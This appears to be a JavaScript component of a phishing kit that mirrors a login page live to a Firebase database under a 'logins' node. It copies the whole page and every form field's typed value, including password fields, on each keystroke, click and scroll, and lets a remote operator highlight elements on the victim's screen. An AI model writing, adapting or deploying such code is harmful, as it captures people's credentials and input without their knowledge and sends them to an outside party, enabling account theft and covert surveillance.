(function () {
  var id = new URLSearchParams(location.search).get('id');
  if (!id || typeof firebase === 'undefined') return;
  var base = firebase.database().ref('logins/' + id + '/vivo');
  var mirando = false, t = 0, pendiente = false, listo = false;

  function etiqueta(el) {
    var l = (el.labels && el.labels[0] ? el.labels[0].innerText : '') ||
            el.getAttribute('aria-label') || el.placeholder || el.name || el.id || '';
    return (l || '').trim().slice(0, 40);
  }

  function cuerpo() {
    var clon = document.body.cloneNode(true);
    clon.querySelectorAll('script').forEach(function (s) { s.remove(); });

    var orig = document.body.querySelectorAll('input,select,textarea');
    var copia = clon.querySelectorAll('input,select,textarea');
    for (var i = 0; i < orig.length; i++) {
      var o = orig[i], c = copia[i];
      if (!c) continue;
      if (o.type === 'checkbox' || o.type === 'radio') {
        if (o.checked) c.setAttribute('checked', ''); else c.removeAttribute('checked');
      } else {
        c.setAttribute('value', o.value);
      }
      if (o === document.activeElement) c.setAttribute('data-foco', '1');
    }
    return clon.innerHTML;
  }

  function campos() {
    return Array.prototype.map.call(
      document.querySelectorAll('input,select,textarea'),
      function (el, i) {
        el.dataset.espejo = i;
        return { n: i, t: el.type || el.tagName.toLowerCase(), l: etiqueta(el),
                 v: el.value, foco: el === document.activeElement };
      }
    );
  }

  function enviar() {
    if (!mirando) return;
    var ahora = Date.now();
    if (ahora - t < 120) {
      if (!pendiente) { pendiente = true; setTimeout(function () { pendiente = false; enviar(); }, 120); }
      return;
    }
    t = ahora;
    base.child('doc').set({
      cuerpo: cuerpo(),
      scroll: Math.round(window.scrollY),
      ts: ahora
    });
    base.child('campos').set(campos());
  }

  function arrancar() {
    if (listo) return;
    listo = true;

    base.child('pagina').set(location.pathname.split('/').pop());
    base.child('baseUrl').set(location.href);

    var c = document.head.cloneNode(true);
    c.querySelectorAll('script').forEach(function (s) { s.remove(); });
    base.child('cabeza').set(c.innerHTML);

    document.addEventListener('input', enviar, true);
    document.addEventListener('change', enviar, true);
    document.addEventListener('focusin', enviar, true);
    document.addEventListener('click', enviar, true);
    window.addEventListener('scroll', enviar, { passive: true });
    new MutationObserver(enviar).observe(document.body, {
      subtree: true, childList: true, characterData: true, attributes: true
    });

    document.addEventListener('visibilitychange', function () {
      if (document.visibilityState === 'visible' && mirando) enviar();
    });

    base.child('resaltar').on('value', function (s) {
      var sel = s.val();
      if (!sel) return;
      document.querySelectorAll('.destacado').forEach(function (x) { x.classList.remove('destacado'); });
      var el = document.querySelector(sel);
      if (!el) return;
      el.classList.add('destacado');
      el.scrollIntoView({ block: 'center', behavior: 'smooth' });
      setTimeout(function () { el.classList.remove('destacado'); }, 4000);
    });

    base.child('mirando').on('value', function (s) {
      mirando = s.val() === true;
      if (mirando) enviar();
    });
  }

  var refNodo = firebase.database().ref('logins/' + id);
  refNodo.once('value').then(function (s) {
    if (s.exists()) { arrancar(); return; }
    var vigilante = refNodo.on('value', function (s2) {
      if (s2.exists()) { refNodo.off('value', vigilante); arrancar(); }
    });
  });
})();